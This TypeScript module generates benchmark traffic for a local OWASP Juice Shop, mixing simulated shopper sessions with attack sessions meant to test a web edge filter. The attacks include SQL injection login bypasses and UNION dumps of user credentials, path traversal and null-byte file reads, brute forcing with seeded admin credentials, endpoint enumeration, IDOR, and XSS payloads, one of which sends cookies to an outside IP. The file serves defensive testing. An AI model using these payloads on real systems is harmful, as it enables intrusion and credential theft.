import { z } from "zod";
import {
  type Rng,
  type SendSpec,
  type Session,
  type SessionContext,
  type SimClient,
  type StepResponse,
  type TrafficProfile,
  createRng,
} from "../traffic";

/**
 * Traffic for OWASP Juice Shop v17, a deliberately vulnerable training application. The attack corpus is
 * meant for a local copy of it and nothing else; the benchmark refuses a non-loopback target.
 */

const BROWSERS = [
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15",
  "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0.0.0",
  "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1",
  "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36",
] as const;

const LEGIT_USERS = 60;
const LEGIT_SPREAD_MS = 30_000;
const SEARCH_TERMS = [
  "apple",
  "juice",
  "banana",
  "orange",
  "lemon",
  "sticker",
  "shirt",
  "owasp",
  "mug",
  "men's",
];
const PRODUCT_IMAGES: Readonly<Record<number, string>> = {
  1: "apple_juice.jpg",
  2: "orange_juice.jpg",
  3: "eggfruit_juice.jpg",
  4: "raspberry_juice.jpg",
  5: "lemon_juice.jpg",
  6: "banana_juice.jpg",
  7: "fan_shirt.jpg",
  8: "fan_girlie.jpg",
  13: "iron-on.jpg",
  14: "magnets.jpg",
  15: "sticker_page.jpg",
};
const PRODUCT_IDS = Object.keys(PRODUCT_IMAGES).map(Number);
const REVIEWS = [
  "Tasty and it arrived quickly.",
  "Good value, I'd buy it again.",
  "Not my favourite, but the kids liked it.",
  "Exactly as described -- thanks!",
  "A bit pricey for what it is.",
];
const PASSWORD = "Bench-passw0rd!";

const loginSchema = z.object({ authentication: z.object({ token: z.string(), bid: z.number() }) });
const createdSchema = z.object({ data: z.object({ id: z.number() }) });
const captchaSchema = z.object({ captchaId: z.number(), answer: z.string() });

function parseBody<T>(schema: z.ZodType<T>, response: StepResponse): T | undefined {
  if (response.status < 200 || response.status >= 300) return undefined;
  try {
    const parsed = schema.safeParse(JSON.parse(response.body));
    return parsed.success ? parsed.data : undefined;
  } catch {
    return undefined;
  }
}

function get(path: string, headers?: Record<string, string>): SendSpec {
  return { method: "GET", path, headers };
}

function search(term: string): string {
  return `/rest/products/search?q=${encodeURIComponent(term)}`;
}

function bearer(token: string): Record<string, string> {
  return { authorization: `Bearer ${token}` };
}

interface Account {
  email: string;
  token: string;
  basketId: number;
}

async function registerAndLogin(
  context: SessionContext,
  email: string,
  mistypeFirst: boolean,
): Promise<Account | undefined> {
  await context.send(get("/api/SecurityQuestions/"));
  const created = parseBody(
    createdSchema,
    await context.send({
      method: "POST",
      path: "/api/Users/",
      json: {
        email,
        password: PASSWORD,
        passwordRepeat: PASSWORD,
        securityQuestion: { id: 1 },
        securityAnswer: "bench",
      },
    }),
  );
  if (created === undefined) return undefined;
  await context.send({
    method: "POST",
    path: "/api/SecurityAnswers/",
    json: { UserId: created.data.id, answer: "bench", SecurityQuestionId: 1 },
  });
  if (mistypeFirst) {
    await context.send({
      method: "POST",
      path: "/rest/user/login",
      json: { email, password: "Bench-passw0rd" },
    });
  }
  const login = parseBody(
    loginSchema,
    await context.send({ method: "POST", path: "/rest/user/login", json: { email, password: PASSWORD } }),
  );
  if (login === undefined) return undefined;
  return { email, token: login.authentication.token, basketId: login.authentication.bid };
}

function legitSession(phase: string, index: number, seed: number): Session {
  const rng = createRng(seed * 1009 + index);
  const client: SimClient = {
    ip: `10.20.${index}.${10 + ((index * 37) % 200)}`,
    userAgent: BROWSERS[index % BROWSERS.length] ?? BROWSERS[0],
  };
  const think = (context: SessionContext): Promise<void> => context.sleep(rng.int(40, 260));
  return {
    id: `${phase}-legit-${index}`,
    label: "legit",
    category: "shopper",
    client,
    startAtMs: rng.int(0, LEGIT_SPREAD_MS),
    async run(context) {
      const home = await context.send(get("/"));
      if (home.blockedByEdge) return;
      for (const asset of ["/styles.css", "/runtime.js", "/polyfills.js", "/vendor.js", "/main.js"]) {
        await context.send(get(asset));
      }
      for (const call of [
        "/rest/admin/application-version",
        "/rest/admin/application-configuration",
        "/assets/i18n/en.json",
        "/rest/languages",
        "/api/Challenges/?name=Score%20Board",
        "/rest/user/whoami",
        "/assets/public/images/JuiceShop_Logo.png",
        "/api/Quantitys/",
        search(""),
      ]) {
        await context.send(get(call));
      }
      await think(context);

      const viewed: number[] = [];
      for (let round = rng.int(1, 3); round > 0; round--) {
        await context.send(get(search(rng.pick(SEARCH_TERMS))));
        for (let views = rng.int(1, 3); views > 0; views--) {
          const productId = rng.pick(PRODUCT_IDS);
          viewed.push(productId);
          await context.send(get(`/api/Products/${productId}`));
          await context.send(get(`/rest/products/${productId}/reviews`));
          await context.send(get(`/assets/public/images/products/${PRODUCT_IMAGES[productId]}`));
          await think(context);
        }
      }

      // Features few visitors use. They are what a learned profile tends to miss.
      if (rng.chance(0.05)) await context.send(get("/api/Feedbacks/"));
      if (rng.chance(0.05)) await context.send(get("/rest/memories/"));
      if (rng.chance(0.04)) await context.send(get("/api/Deliverys"));
      if (rng.chance(0.04)) await context.send(get(`/rest/track-order/${rng.int(1000, 9999)}-abc`));
      if (rng.chance(0.03)) await context.send(get("/ftp/legal.md"));

      if (!rng.chance(0.7)) return;
      const account = await registerAndLogin(context, `${phase}-${index}@immune-bench.test`, rng.chance(0.1));
      if (account === undefined) return;
      const auth = bearer(account.token);
      await context.send(get("/rest/user/whoami", auth));
      await context.send(get(`/rest/basket/${account.basketId}`, auth));
      const itemIds: number[] = [];
      for (const productId of [...new Set(viewed)].slice(0, rng.int(1, 3))) {
        const added = parseBody(
          createdSchema,
          await context.send({
            method: "POST",
            path: "/api/BasketItems/",
            headers: auth,
            json: { ProductId: productId, BasketId: String(account.basketId), quantity: 1 },
          }),
        );
        if (added !== undefined) itemIds.push(added.data.id);
        await think(context);
      }
      const firstItem = itemIds[0];
      if (firstItem !== undefined && rng.chance(0.35)) {
        await context.send({
          method: "PUT",
          path: `/api/BasketItems/${firstItem}`,
          headers: auth,
          json: { quantity: 2 },
        });
      }
      const lastItem = itemIds[itemIds.length - 1];
      if (lastItem !== undefined && itemIds.length > 1 && rng.chance(0.3)) {
        await context.send({ method: "DELETE", path: `/api/BasketItems/${lastItem}`, headers: auth });
      }
      await context.send(get(`/rest/basket/${account.basketId}`, auth));
      if (rng.chance(0.4)) {
        await context.send({
          method: "PUT",
          path: `/rest/products/${rng.pick(viewed)}/reviews`,
          headers: auth,
          json: { message: rng.pick(REVIEWS), author: account.email },
        });
      }
      if (rng.chance(0.25)) {
        const captcha = parseBody(captchaSchema, await context.send(get("/rest/captcha/")));
        if (captcha !== undefined) {
          await context.send({
            method: "POST",
            path: "/api/Feedbacks/",
            headers: auth,
            json: {
              captchaId: captcha.captchaId,
              captcha: captcha.answer,
              comment: rng.pick(REVIEWS),
              rating: rng.int(3, 5),
            },
          });
        }
      }
    },
  };
}

function legitSessions(phase: string, seed: number): Session[] {
  return Array.from({ length: LEGIT_USERS }, (_, index) => legitSession(phase, index, seed));
}

const hasToken = (response: StepResponse): boolean => parseBody(loginSchema, response) !== undefined;
const ok = (response: StepResponse): boolean => response.status >= 200 && response.status < 300;
const okWith =
  (marker: string) =>
  (response: StepResponse): boolean =>
    ok(response) && response.body.includes(marker);

interface AttackPlan {
  category: string;
  /** Third octet of the attacking /24. */
  network: number;
  sources: number;
  startAtMs: number;
  userAgent(source: number): string;
  /** Pause between requests, in ms. */
  pace: [number, number];
  steps(source: number, rng: Rng): (SendSpec | ((context: SessionContext) => Promise<void>))[];
}

const browser = (source: number): string => BROWSERS[source % BROWSERS.length] ?? BROWSERS[0];

function login(email: string, password: string): SendSpec {
  return { method: "POST", path: "/rest/user/login", json: { email, password }, succeeded: hasToken };
}

const COMMON_PASSWORDS = [
  "123456",
  "password",
  "12345678",
  "qwerty",
  "abc123",
  "111111",
  "letmein",
  "monkey",
  "dragon",
  "iloveyou",
  "admin",
  "welcome",
  "login",
  "princess",
  "sunshine",
  "master",
  "hello",
  "freedom",
  "whatever",
  "trustno1",
  "passw0rd",
  "shadow",
  "superman",
  "michael",
  "football",
  "baseball",
  "jordan",
  "harley",
  "ranger",
  "hunter",
  "buster",
  "soccer",
  "tigger",
  "charlie",
  "robert",
  "thomas",
  "hockey",
  "killer",
  "george",
  "andrew",
  "pepper",
  "zxcvbn",
  "daniel",
  "access",
  "joshua",
  "maggie",
  "starwars",
  "silver",
  "william",
  "dallas",
  "yankees",
  "hannah",
  "ginger",
  "summer",
  "ashley",
  "nicole",
  "chelsea",
  "matthew",
  "amanda",
  "orange",
] as const;
/** Real credentials of the seeded Juice Shop accounts; where they sit in the list is where the guess lands. */
const BRUTE_FORCE_TARGETS = [
  { email: "admin@juice-sh.op", password: "admin123", position: 44 },
  { email: "jim@juice-sh.op", password: "ncc-1701", position: 37 },
  { email: "bender@juice-sh.op", password: undefined, position: 0 },
  { email: "mc.safesearch@juice-sh.op", password: undefined, position: 0 },
  { email: "support@juice-sh.op", password: undefined, position: 0 },
] as const;

const ENUMERATION_WORDLIST = [
  "/admin",
  "/admin.php",
  "/administrator/",
  "/login.php",
  "/api/v1/users",
  "/api/users",
  "/api/admin",
  "/rest/admin",
  "/backup",
  "/backup.zip",
  "/db",
  "/debug",
  "/console",
  "/actuator/health",
  "/actuator/env",
  "/swagger.json",
  "/graphql",
  "/v1",
  "/v2/api-docs",
  "/test",
  "/tmp",
  "/old",
  "/dev",
  "/staging",
  "/config",
  "/config.json",
  "/settings",
  "/private",
  "/secret",
  "/dashboard",
  "/manage",
  "/portal",
  "/user",
  "/users",
  "/account",
  "/accounts",
  "/api/keys",
  "/api/tokens",
  "/api/config",
  "/api/debug",
  "/rest/users",
  "/rest/config",
  "/status",
  "/health",
  "/info",
  "/version",
  "/robots.txt",
  "/sitemap.xml",
  "/crossdomain.xml",
  "/install",
  "/setup",
  "/upload",
  "/uploads",
  "/files",
  "/download",
  "/logs",
  "/log",
  "/data",
  "/dump",
  "/export",
] as const;

const TRAVERSAL_AND_FILES: readonly SendSpec[] = [
  get("/.env"),
  get("/.env.local"),
  get("/.git/config"),
  get("/.git/HEAD"),
  get("/.aws/credentials"),
  get("/wp-login.php"),
  get("/wp-admin/"),
  get("/phpmyadmin/"),
  get("/xmlrpc.php"),
  get("/ftp/../../etc/passwd"),
  get("/ftp/%2e%2e%2f%2e%2e%2fetc%2fpasswd"),
  get("/..%252f..%252fetc/passwd"),
  get("/assets/public/images/../../../package.json"),
  // The generator asks for JSON, so the directory index comes back as a JSON array of file names.
  { ...get("/ftp/"), succeeded: okWith("acquisitions.md") },
  { ...get("/ftp/acquisitions.md"), succeeded: okWith("confidential") },
  { ...get("/ftp/package.json.bak%2500.md"), succeeded: okWith("juice-shop") },
  { ...get("/ftp/coupons_2013.md.bak%2500.md"), succeeded: ok },
  { ...get("/ftp/eastere.gg%2500.md"), succeeded: ok },
  { ...get("/encryptionkeys/jwt.pub"), succeeded: okWith("PUBLIC KEY") },
  { ...get("/support/logs"), succeeded: okWith("access.log") },
  get("/ftp/package.json.bak"),
  get("/ftp/suspicious_errors.yml"),
];

const SQLI_LOGIN_EMAILS = [
  "' or 1=1--",
  "admin@juice-sh.op'--",
  "' OR true--",
  "jim@juice-sh.op'--",
  "bender@juice-sh.op'--",
  "' OR '1'='1'--",
  "admin@juice-sh.op'/*",
  "' or 1=1 limit 1--",
] as const;

const UNION_USERS = "qwert')) UNION SELECT id,email,password,'4','5','6','7','8','9' FROM Users--";
const SQLI_SEARCHES: readonly SendSpec[] = [
  get(search("'))--")),
  { ...get(search(UNION_USERS)), succeeded: okWith("admin@juice-sh.op") },
  { ...get(search(UNION_USERS.replaceAll(" ", "/**/"))), succeeded: okWith("admin@juice-sh.op") },
  {
    ...get(search("x')) UNION SELECT sql,'2','3','4','5','6','7','8','9' FROM sqlite_master--")),
    succeeded: okWith("CREATE TABLE"),
  },
  get(search("' or 1=1--")),
  get(search("apple')) AND 1=1--")),
  get(search("apple')) ORDER BY 9--")),
  get(search("'; DROP TABLE Users--")),
  get(search("1' AND sleep(2)--")),
];

const XSS_PAYLOADS = [
  '<iframe src="javascript:alert(`xss`)">',
  "<script>alert(1)</script>",
  "<img src=x onerror=alert(1)>",
  "<svg onload=alert(1)>",
  '"><script>document.location="http://203.0.113.9/?c="+document.cookie</script>',
  "<body onload=alert(1)>",
  "<a href=javascript:alert(1)>x</a>",
  "<details open ontoggle=alert(1)>",
] as const;

const ADMIN_PATHS: readonly SendSpec[] = [
  get("/administration"),
  get("/api/Users"),
  get("/api/Users/1"),
  get("/rest/user/authentication-details"),
  get("/api/Complaints"),
  get("/api/Recycles"),
  get("/api/SecurityAnswers"),
  get("/api/BasketItems"),
  get("/api/Cards"),
  get("/rest/order-history/orders"),
  get("/rest/wallet/balance"),
  { ...get("/metrics"), succeeded: okWith("# HELP") },
  { ...get("/api-docs/"), succeeded: okWith("Swagger") },
  // Public by design (the storefront loads it on every visit), so fetching it is not counted as a success.
  get("/rest/admin/application-configuration"),
  get("/accounting"),
];

const METHOD_ABUSE: readonly SendSpec[] = [
  {
    method: "PUT",
    path: "/api/Products/1",
    json: { description: "edited without logging in" },
    succeeded: ok,
  },
  { method: "DELETE", path: "/api/Products/2", succeeded: ok },
  { method: "POST", path: "/api/Products", json: { name: "free", price: 0 }, succeeded: ok },
  { method: "DELETE", path: "/api/Feedbacks/1", succeeded: ok },
  { method: "PUT", path: "/api/Users/1", json: { role: "admin" }, succeeded: ok },
  { method: "DELETE", path: "/rest/basket/1", succeeded: ok },
  { method: "PATCH", path: "/rest/user/login" },
  { method: "PUT", path: "/rest/products/search" },
  { method: "TRACE", path: "/" },
  { method: "OPTIONS", path: "/api/Users" },
];

function attackerAccount(
  category: string,
  source: number,
): (context: SessionContext) => Promise<Account | undefined> {
  return (context) => registerAndLogin(context, `visitor-${category}-${source}@immune-bench.test`, false);
}

const ATTACK_PLANS: readonly AttackPlan[] = [
  {
    category: "sqli-login",
    network: 1,
    sources: 3,
    startAtMs: 6000,
    userAgent: browser,
    pace: [60, 240],
    steps: () =>
      SQLI_LOGIN_EMAILS.map((email) => ({
        method: "POST",
        path: "/rest/user/login",
        json: { email, password: "x" },
        succeeded: hasToken,
      })),
  },
  {
    category: "sqli-search",
    network: 2,
    sources: 3,
    startAtMs: 9000,
    userAgent: (source) => (source === 0 ? "sqlmap/1.8.4#stable (https://sqlmap.org)" : browser(source)),
    pace: [40, 160],
    steps: () => [...SQLI_SEARCHES],
  },
  {
    category: "traversal-and-files",
    network: 3,
    sources: 4,
    startAtMs: 4000,
    userAgent: browser,
    pace: [30, 120],
    steps: () => [...TRAVERSAL_AND_FILES],
  },
  {
    category: "login-bruteforce",
    network: 4,
    sources: BRUTE_FORCE_TARGETS.length,
    startAtMs: 12_000,
    userAgent: (source) => (source === 4 ? "Mozilla/5.0 (Hydra)" : browser(source)),
    pace: [25, 70],
    steps: (source) => {
      const target = BRUTE_FORCE_TARGETS[source];
      if (target === undefined) throw new Error("brute force source without a target");
      const passwords: string[] = [...COMMON_PASSWORDS];
      if (target.password !== undefined) passwords.splice(target.position, 0, target.password);
      return passwords.map((password) => login(target.email, password));
    },
  },
  {
    category: "route-enumeration",
    network: 5,
    sources: 4,
    startAtMs: 2000,
    userAgent: (source) =>
      source === 0
        ? "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:Port Check)"
        : source === 1
          ? "gobuster/3.6"
          : browser(source),
    pace: [15, 60],
    steps: () => ENUMERATION_WORDLIST.map((path) => get(path)),
  },
  {
    category: "admin-access",
    network: 6,
    sources: 3,
    startAtMs: 15_000,
    userAgent: browser,
    pace: [80, 300],
    steps: () => [...ADMIN_PATHS],
  },
  {
    category: "xss-reflected",
    network: 7,
    sources: 2,
    startAtMs: 18_000,
    userAgent: browser,
    pace: [80, 300],
    steps: () => [
      ...XSS_PAYLOADS.map((payload) => get(search(payload))),
      ...XSS_PAYLOADS.slice(0, 3).map((payload) => get(`/rest/track-order/${encodeURIComponent(payload)}`)),
    ],
  },
  {
    category: "method-abuse",
    network: 8,
    sources: 3,
    startAtMs: 20_000,
    userAgent: browser,
    pace: [80, 300],
    steps: () => [...METHOD_ABUSE],
  },
  {
    // Every request here is one the application serves to ordinary users; only who asks for what is wrong.
    category: "broken-authorization",
    network: 9,
    sources: 3,
    startAtMs: 8000,
    userAgent: browser,
    pace: [150, 500],
    steps: (source) => [
      async (context) => {
        await context.send(get("/"));
        const account = await attackerAccount("idor", source)(context);
        if (account === undefined) return;
        const auth = bearer(account.token);
        await context.send(get(`/rest/basket/${account.basketId}`, auth));
        for (const victimBasket of [1, 2, 3]) {
          await context.sleep(200);
          await context.send({
            ...get(`/rest/basket/${victimBasket}`, auth),
            succeeded: (response) => ok(response) && response.body.includes('"UserId"'),
          });
        }
      },
    ],
  },
  {
    category: "business-logic",
    network: 10,
    sources: 2,
    startAtMs: 11_000,
    userAgent: browser,
    pace: [150, 500],
    steps: (source) => [
      async (context) => {
        await context.send(get("/"));
        const account = await attackerAccount("logic", source)(context);
        if (account === undefined) return;
        const auth = bearer(account.token);
        await context.send({
          method: "POST",
          path: "/api/BasketItems/",
          headers: auth,
          json: { ProductId: 1, BasketId: String(account.basketId), quantity: -100 },
          succeeded: okWith('"quantity":-100'),
        });
        await context.sleep(200);
        await context.send({
          method: "PUT",
          path: "/rest/products/1/reviews",
          headers: auth,
          json: { message: "Written under someone else's name.", author: "admin@juice-sh.op" },
          succeeded: ok,
        });
        await context.sleep(200);
        const captcha = parseBody(captchaSchema, await context.send(get("/rest/captcha/")));
        if (captcha === undefined) return;
        await context.send({
          method: "POST",
          path: "/api/Feedbacks/",
          headers: auth,
          json: {
            UserId: 1,
            captchaId: captcha.captchaId,
            captcha: captcha.answer,
            comment: "Posted as user 1.",
            rating: 1,
          },
          succeeded: okWith('"UserId":1'),
        });
      },
    ],
  },
];

/**
 * CVE-2026-27979 shape: a POST carrying `next-resume: 1` with a large body, sent to endpoints real users
 * POST to, from a browser user agent, one source per request burst. Juice Shop is not a Next.js
 * application and is not vulnerable to it, so whether the exploit works is never measured here: the only
 * thing recorded is whether the edge let the request through.
 */
export const CVE_NEXT_RESUME_CATEGORY = "cve-2026-27979-next-resume";
export const CVE_NEXT_RESUME_HEADER = { name: "next-resume", value: "1" } as const;
const CVE_BODY_BYTES = 300 * 1024;
const CVE_TARGETS = ["/rest/user/login", "/api/Users/", "/api/Feedbacks/"];

const CVE_PLAN: AttackPlan = {
  category: CVE_NEXT_RESUME_CATEGORY,
  network: 11,
  sources: 8,
  startAtMs: 9000,
  userAgent: browser,
  pace: [200, 600],
  steps: (source, rng) =>
    CVE_TARGETS.map(
      (path): SendSpec => ({
        method: "POST",
        path,
        headers: { [CVE_NEXT_RESUME_HEADER.name]: CVE_NEXT_RESUME_HEADER.value },
        json: { resume: `${source}-${rng.int(0, 1_000_000)}-`.padEnd(CVE_BODY_BYTES, "A") },
      }),
    ),
};

function attackSessions(seed: number): Session[] {
  return [...ATTACK_PLANS, CVE_PLAN].flatMap((plan) =>
    Array.from({ length: plan.sources }, (_, source): Session => {
      const rng = createRng(seed * 7919 + plan.network * 101 + source);
      return {
        id: `attack-${plan.category}-${source}`,
        label: "attack",
        category: plan.category,
        client: { ip: `10.66.${plan.network}.${20 + source * 7}`, userAgent: plan.userAgent(source) },
        startAtMs: plan.startAtMs + source * 400,
        async run(context) {
          for (const step of plan.steps(source, rng)) {
            if (typeof step === "function") await step(context);
            else await context.send(step);
            await context.sleep(rng.int(plan.pace[0], plan.pace[1]));
          }
        },
      };
    }),
  );
}

export const juiceShopProfile: TrafficProfile = {
  name: "OWASP Juice Shop v17",
  learning: (seed) => legitSessions("learn", seed),
  measurement: (seed) => [...legitSessions("shop", seed + 1), ...attackSessions(seed)],
};

export default juiceShopProfile;
